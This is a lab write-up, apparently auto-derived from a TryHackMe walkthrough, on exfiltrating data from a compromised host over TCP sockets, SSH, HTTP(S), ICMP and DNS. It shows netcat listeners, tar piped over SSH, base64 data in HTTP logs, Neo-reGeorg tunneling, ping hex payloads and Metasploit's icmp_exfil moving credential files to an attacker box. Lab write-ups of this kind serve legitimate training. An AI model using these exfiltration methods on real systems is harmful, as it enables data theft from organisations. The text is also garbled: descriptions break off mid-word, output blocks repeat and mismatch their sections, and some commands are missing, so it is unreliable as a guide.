# Data Exfiltration

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-511E3CD9E8B057E1`
> Repository: jesusgavancho/TryHackMe_and_HackTheBox
> Original path: Data Exfiltration.md
> Source: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/Data%20Exfiltration.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

Welcome to Data Exfiltration Cybercriminals use various internet attacks against companies for different purposes. In most cases, many of these attacks end in data breaches, where threat actors steal sensitive data to sell it on the dark web or publish it online. Someone may ask: how does a threat actor transfer stolen data from a company's network to the outside, also known as a data breach, without being detected? The answer varies. There are many techniques that a threat actor can perform, including data exfiltration. Data exfiltration is a non-traditional approach for copying and transferring data from a compromised to an attacker's machine. The data exfiltration technique is used to emu

## Concept

Welcome to Data Exfiltration Cybercriminals use various internet attacks against companies for different purposes. In most cases, many of these attacks end in data breaches, where threat actors steal sensitive data to sell it on the dark web or publish it online. Someone may ask: how does a threat actor transfer stolen data from a company's network to the outside, also known as a data breach, without being detected? The answer varies. There are many techniques that a threat actor can perform, including data exfiltration. Data exfiltration is a non-traditional approach for copying and transferring data from a compromised to an attacker's machine. The data exfiltration technique is used to emu

## Objective

Reproduce the documented solution for Data Exfiltration and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Network Infrastructure
- Exfiltration using TCP socket
- Exfiltration using TCP socket (command 2)
- Exfiltration using TCP socket (command 3)

## Tools

nmap, curl, netcat, python, strings, file, wireshark, tcpdump, cyberchef, dig

## Phases

### analysis: Network Infrastructure

Network Infrastructure For this room, we have built a network to simulate practical scenarios where we can perform data exfiltration and tunneling using various network protocols. The provided VM contains two separated networks with multiple clients. We also have a "JumpBox" machine that accesses both networks. The following diagram shows more information about the network environment used in this room. Use the network diagram for your reference during the coming tasks for various protocols. We

Documented artifact:
Connect to the VM via the SSH client

           
			
root@AttackBox$ ssh thm@MACHINE_IP

**Expected:** shows more information about the network environment used in this room.

### exfiltration: Exfiltration using TCP socket

This task shows how to exfiltrate data over TCP using data encoding. Using the TCP socket is one of the data exfiltration techniques that an attacker may use in a non-secured environment where they know there are no network-based security products. If we are in a well-secured environment, then this kind of exfiltration is not recommended. This exfiltration type is easy to detect because we rely on non-standard protocols. Besides the TCP socket, we will also use various other techniques, includin

Documented artifact:
Listening on port TCP/8080 in the JumpBox

           
			
thm@jump-box$ nc -lvp 8080 > /tmp/task4-creds.data
Listening on [0.0.0.0] (family 0, port 8080)

**Expected:** Checking the creds.txt file on the victim machine

           
			
thm@victim1:~$ cat task4/creds.txt
admin:password
Admin:123456
root:toor
...
Confirming the received data

           
			
thm@jump-box$ cat task4/creds.txt
admin:password
Admin:123456
root:toor

### exfiltration: Exfiltration using TCP socket (command 2)

This task shows how to exfiltrate data over TCP using data encoding. Using the TCP socket is one of the data exfiltration techniques that an attacker may use in a non-secured environment where they know there are no network-based security products. If we are in a well-secured environment, then this kind of exfiltration is not recommended. This exfiltration type is easy to detect because we rely on non-standard protocols. Besides the TCP socket, we will also use various other techniques, includin

Documented artifact:
Connect to the victim from the JumpBox

           
			
thm@jump-box$ ssh thm@victim1.thm.com

**Expected:** Checking the creds.txt file on the victim machine

           
			
thm@victim1:~$ cat task4/creds.txt
admin:password
Admin:123456
root:toor
...
Confirming the received data

           
			
thm@jump-box$ cat task4/creds.txt
admin:password
Admin:123456
root:toor

### exfiltration: Exfiltration using TCP socket (command 3)

This task shows how to exfiltrate data over TCP using data encoding. Using the TCP socket is one of the data exfiltration techniques that an attacker may use in a non-secured environment where they know there are no network-based security products. If we are in a well-secured environment, then this kind of exfiltration is not recommended. This exfiltration type is easy to detect because we rely on non-standard protocols. Besides the TCP socket, we will also use various other techniques, includin

Documented artifact:
Connect to the victim from the AttackBox

           
			
root@AttackBox$ ssh thm@{target_ip} -p 2022

**Expected:** Checking the creds.txt file on the victim machine

           
			
thm@victim1:~$ cat task4/creds.txt
admin:password
Admin:123456
root:toor
...
Confirming the received data

           
			
thm@jump-box$ cat task4/creds.txt
admin:password
Admin:123456
root:toor

### exfiltration: Exfiltration using SSH

In this task we will show how to use SSH protocol to exfiltrate data over to an attacking machine. SSH protocol establishes a secure channel to interact and move data between the client and server, so all transmission data is encrypted over the network or the Internet. To transfer data over the SSH, we can use either the Secure Copy Protocol SCP or the SSH client. Let's assume that we don't have the SCP command available to transfer data over SSH. Thus, we will focus more on the SSH client in th

Documented artifact:
Exfiltration data from the victim1 machine

           
			
thm@victim1:$ tar cf - task5/ | ssh thm@jump.thm.com "cd /tmp/; tar xpf -"

**Expected:** The data that needs to be transferred

           
			
thm@victim1:~$ cat task5/creds.txt
admin:password
Admin:123456
root:toor
...
Checking the received data

           
			
thm@jump-box$ cd /tmp/task5/
thm@jump-box:/tmp/task5$ cat creds.txt
admin:password
Admin:123456
root:toor

### exfiltration: Exfiltrate using HTTP(S)

Before going further, ensure that you have the fundamental knowledge of network protocols before diving into this task and the upcoming tasks. This task explains how to use the HTTP/HTTPS protocol to exfiltrate data from a victim to an attacker's machine. As a requirement for this technique, an attacker needs control over a webserver with a server-side programming language installed and enabled. We will show a PHP-based scenario in this task, but it can be implemented in any other programming la

Documented artifact:

**Expected:** Inspecting the Apache log file

           
			
thm@jump-box:~$ ssh thm@web.thm.com
thm@web-thm:~$ sudo cat /var/log/apache2/access.log
[sudo] password for thm:
{target_ip} - - [22/Apr/2022:12:03:11 +0100] "GET /example.php?file=dGhtOnRyeWhhY2ttZQo= HTTP/1.1" 200 147 "-" "curl/7.68.0"
{target_ip} - - [22/Apr/2022:12:03:25 +0100] "POST /example.php HTTP/1.1" 200 147 "-" "curl/7.68.0"
...
Checking the Secret folder!

           
			
thm@victim1:~$ ls -l
total 12
drwxr-xr-x 1 root root 4096 Jun 19 19:44 task4
drwxr-xr-x 1 root root 4096 Jun 19 19:44 task5
drwxr-xr-x 1 root root 4096 Jun 19 19:44 task6
drwxr-xr-x 1 root root 4096 Jun 19 19:43 task9
...
Generating encrypted Tunneling Clients with a selected password!

           
			
root@AttackBox:/opt/Neo-reGeorg# python3 neoreg.py generate -k thm                                                                                                                                                                              

          "$$$$$$''  'M$  '$$$@m
        :$$$$$$$$$$$$$$''$$$$'
       '$'    'JZI'$$&  $$$$'
                 '$$$  '$$$$
                 $$$$  J$$$$'
                m$$$$  $$$$,
                $$$$@  '$$$$_

### exfiltration: Exfiltrate using HTTP(S) (command 2)

Before going further, ensure that you have the fundamental knowledge of network protocols before diving into this task and the upcoming tasks. This task explains how to use the HTTP/HTTPS protocol to exfiltrate data from a victim to an attacker's machine. As a requirement for this technique, an attacker needs control over a webserver with a server-side programming language installed and enabled. We will show a PHP-based scenario in this task, but it can be implemented in any other programming la

Documented artifact:
Connecting to Victim1 machine from Jump Box

           
			
thm@jump-box:~$ ssh thm@victim1.thm.com

**Expected:** Inspecting the Apache log file

           
			
thm@jump-box:~$ ssh thm@web.thm.com
thm@web-thm:~$ sudo cat /var/log/apache2/access.log
[sudo] password for thm:
{target_ip} - - [22/Apr/2022:12:03:11 +0100] "GET /example.php?file=dGhtOnRyeWhhY2ttZQo= HTTP/1.1" 200 147 "-" "curl/7.68.0"
{target_ip} - - [22/Apr/2022:12:03:25 +0100] "POST /example.php HTTP/1.1" 200 147 "-" "curl/7.68.0"
...
Checking the Secret folder!

           
			
thm@victim1:~$ ls -l
total 12
drwxr-xr-x 1 root root 4096 Jun 19 19:44 task4
drwxr-xr-x 1 root root 4096 Jun 19 19:44 task5
drwxr-xr-x 1 root root 4096 Jun 19 19:44 task6
drwxr-xr-x 1 root root 4096 Jun 19 19:43 task9
...
Generating encrypted Tunneling Clients with a selected password!

           
			
root@AttackBox:/opt/Neo-reGeorg# python3 neoreg.py generate -k thm                                                                                                                                                                              

          "$$$$$$''  'M$  '$$$@m
        :$$$$$$$$$$$$$$''$$$$'
       '$'    'JZI'$$&  $$$$'
                 '$$$  '$$$$
                 $$$$  J$$$$'
                m$$$$  $$$$,
                $$$$@  '$$$$_

### exfiltration: Exfiltrate using HTTP(S) (command 3)

Before going further, ensure that you have the fundamental knowledge of network protocols before diving into this task and the upcoming tasks. This task explains how to use the HTTP/HTTPS protocol to exfiltrate data from a victim to an attacker's machine. As a requirement for this technique, an attacker needs control over a webserver with a server-side programming language installed and enabled. We will show a PHP-based scenario in this task, but it can be implemented in any other programming la

Documented artifact:
Connecting to Victim1 machine from AttackBox

           
			
thm@attacker$ ssh thm@{target_ip} -p 2022

**Expected:** Inspecting the Apache log file

           
			
thm@jump-box:~$ ssh thm@web.thm.com
thm@web-thm:~$ sudo cat /var/log/apache2/access.log
[sudo] password for thm:
{target_ip} - - [22/Apr/2022:12:03:11 +0100] "GET /example.php?file=dGhtOnRyeWhhY2ttZQo= HTTP/1.1" 200 147 "-" "curl/7.68.0"
{target_ip} - - [22/Apr/2022:12:03:25 +0100] "POST /example.php HTTP/1.1" 200 147 "-" "curl/7.68.0"
...
Checking the Secret folder!

           
			
thm@victim1:~$ ls -l
total 12
drwxr-xr-x 1 root root 4096 Jun 19 19:44 task4
drwxr-xr-x 1 root root 4096 Jun 19 19:44 task5
drwxr-xr-x 1 root root 4096 Jun 19 19:44 task6
drwxr-xr-x 1 root root 4096 Jun 19 19:43 task9
...
Generating encrypted Tunneling Clients with a selected password!

           
			
root@AttackBox:/opt/Neo-reGeorg# python3 neoreg.py generate -k thm                                                                                                                                                                              

          "$$$$$$''  'M$  '$$$@m
        :$$$$$$$$$$$$$$''$$$$'
       '$'    'JZI'$$&  $$$$'
                 '$$$  '$$$$
                 $$$$  J$$$$'
                m$$$$  $$$$,
                $$$$@  '$$$$_

### exfiltration: Exfiltration using ICMP

In this task, we will be showing how to exfiltrate data using the ICMP protocol. ICMP stands for Internet Control Message Protocol, and it is a network layer protocol used to handle error reporting. If you need more information about ICMP and the fundamentals of computer networking, you may visit the following THM room: What is Networking. Network devices such as routers use ICMP protocol to check network connectivities between devices. Note that the ICMP protocol is not a transport protocol to

Documented artifact:
Sending one ICMP packet using the PING Command

           
                
thm@AttackBox$ ping {target_ip} -c 1

**Expected:** Using the xxd command to convert text to Hex

           
                
root@AttackBox$ echo "thm:tryhackme" | xxd -p 
74686d3a7472796861636b6d650a
...
Set the interface in MSF

           
                
msf5 auxiliary(server/icmp_exfil) > set INTERFACE eth0
INTERFACE => eth0
msf5 auxiliary(server/icmp_exfil) > run
    
[*] ICMP Listener started on eth0 (ATTACKBOX_IP). Monitoring for trigger packet containing ^BOF
[*] Filename expected in initial packet, directly following trigger (e.g. ^BOFfilename.ext)
...
Receiving Data in MSF

           
                
msf5 auxiliary(server/icmp_exfil) > run
    
[*] ICMP Listener started on eth0 (ATTACKBOX_IP). Monitoring for trigger packet containing ^BOF
[*] Filename expected in initial packet, directly following trigger (e.g. ^BOFfilename.ext)
[+] Beginning capture of "file.txt" data
[*] 30 bytes of data received in total
[+] End of File received. Saving "file.txt" to loot
[+] Incoming file "file.txt" saved to loot
[+] Loot filename: /root/.msf4/loot/20220425212408_default_ATTACKBOX_IP_icmp_exfil_838825.txt
...
root@ip-10-10-99-235:/opt/Neo-reGeorg/neoreg_servers# msfconsole -q
msf5 > use auxiliary/server/icmp_exfil
msf5 auxiliary(

### exfiltration: Exfiltration using ICMP (command 2)

In this task, we will be showing how to exfiltrate data using the ICMP protocol. ICMP stands for Internet Control Message Protocol, and it is a network layer protocol used to handle error reporting. If you need more information about ICMP and the fundamentals of computer networking, you may visit the following THM room: What is Networking. Network devices such as routers use ICMP protocol to check network connectivities between devices. Note that the ICMP protocol is not a transport protocol to

Documented artifact:
Send Hex using the ping command.

           
                
root@AttackBox$ ping {target_ip} -c 1 -p 74686d3a7472796861636b6d650a

**Expected:** Using the xxd command to convert text to Hex

           
                
root@AttackBox$ echo "thm:tryhackme" | xxd -p 
74686d3a7472796861636b6d650a
...
Set the interface in MSF

           
                
msf5 auxiliary(server/icmp_exfil) > set INTERFACE eth0
INTERFACE => eth0
msf5 auxiliary(server/icmp_exfil) > run
    
[*] ICMP Listener started on eth0 (ATTACKBOX_IP). Monitoring for trigger packet containing ^BOF
[*] Filename expected in initial packet, directly following trigger (e.g. ^BOFfilename.ext)
...
Receiving Data in MSF

           
                
msf5 auxiliary(server/icmp_exfil) > run
    
[*] ICMP Listener started on eth0 (ATTACKBOX_IP). Monitoring for trigger packet containing ^BOF
[*] Filename expected in initial packet, directly following trigger (e.g. ^BOFfilename.ext)
[+] Beginning capture of "file.txt" data
[*] 30 bytes of data received in total
[+] End of File received. Saving "file.txt" to loot
[+] Incoming file "file.txt" saved to loot
[+] Loot filename: /root/.msf4/loot/20220425212408_default_ATTACKBOX_IP_icmp_exfil_838825.txt
...
root@ip-10-10-99-235:/opt/Neo-reGeorg/neoreg_servers# msfconsole -q
msf5 > use auxiliary/server/icmp_exfil
msf5 auxiliary(

### exfiltration: Exfiltration using ICMP (command 3)

In this task, we will be showing how to exfiltrate data using the ICMP protocol. ICMP stands for Internet Control Message Protocol, and it is a network layer protocol used to handle error reporting. If you need more information about ICMP and the fundamentals of computer networking, you may visit the following THM room: What is Networking. Network devices such as routers use ICMP protocol to check network connectivities between devices. Note that the ICMP protocol is not a transport protocol to

Documented artifact:
Set the BPF_FILTER in MSF 

           
                
msf5 > use auxiliary/server/icmp_exfil
msf5 auxiliary(server/icmp_exfil) > set BPF_FILTER icmp and not src ATTACKBOX_IP
BPF_FILTER => icmp and not src ATTACKBOX_IP

**Expected:** Using the xxd command to convert text to Hex

           
                
root@AttackBox$ echo "thm:tryhackme" | xxd -p 
74686d3a7472796861636b6d650a
...
Set the interface in MSF

           
                
msf5 auxiliary(server/icmp_exfil) > set INTERFACE eth0
INTERFACE => eth0
msf5 auxiliary(server/icmp_exfil) > run
    
[*] ICMP Listener started on eth0 (ATTACKBOX_IP). Monitoring for trigger packet containing ^BOF
[*] Filename expected in initial packet, directly following trigger (e.g. ^BOFfilename.ext)
...
Receiving Data in MSF

           
                
msf5 auxiliary(server/icmp_exfil) > run
    
[*] ICMP Listener started on eth0 (ATTACKBOX_IP). Monitoring for trigger packet containing ^BOF
[*] Filename expected in initial packet, directly following trigger (e.g. ^BOFfilename.ext)
[+] Beginning capture of "file.txt" data
[*] 30 bytes of data received in total
[+] End of File received. Saving "file.txt" to loot
[+] Incoming file "file.txt" saved to loot
[+] Loot filename: /root/.msf4/loot/20220425212408_default_ATTACKBOX_IP_icmp_exfil_838825.txt
...
root@ip-10-10-99-235:/opt/Neo-reGeorg/neoreg_servers# msfconsole -q
msf5 > use auxiliary/server/icmp_exfil
msf5 auxiliary(

### analysis: DNS Configurations

DNS Configuration To perform exfiltration via the DNS protocol, you need to control a domain name and set up DNS records, including NS, A, or TXT. Thus, we provide a web interface to make it easy for you to add and modify the DNS records. The following domain name is set up and ready for the DNS exfiltration task: tunnel.com. To access the website, you may visit the following link: http://{target_ip}/ or https://10-10-20-177.p.thmlabs.com/ without the need for a VPN. Once you choose the domain

Documented artifact:
Edit Netplan Configuration File

           
			
root@AttackBox:~# nano /etc/netplan/aws-vmimport-netplan.yaml

## Source

- Repository: `jesusgavancho/TryHackMe_and_HackTheBox`
- Path: `Data Exfiltration.md`
- Commit: `79a1966038832fba66dd39cfa0d8a08622530192`
- URL: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/Data%20Exfiltration.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
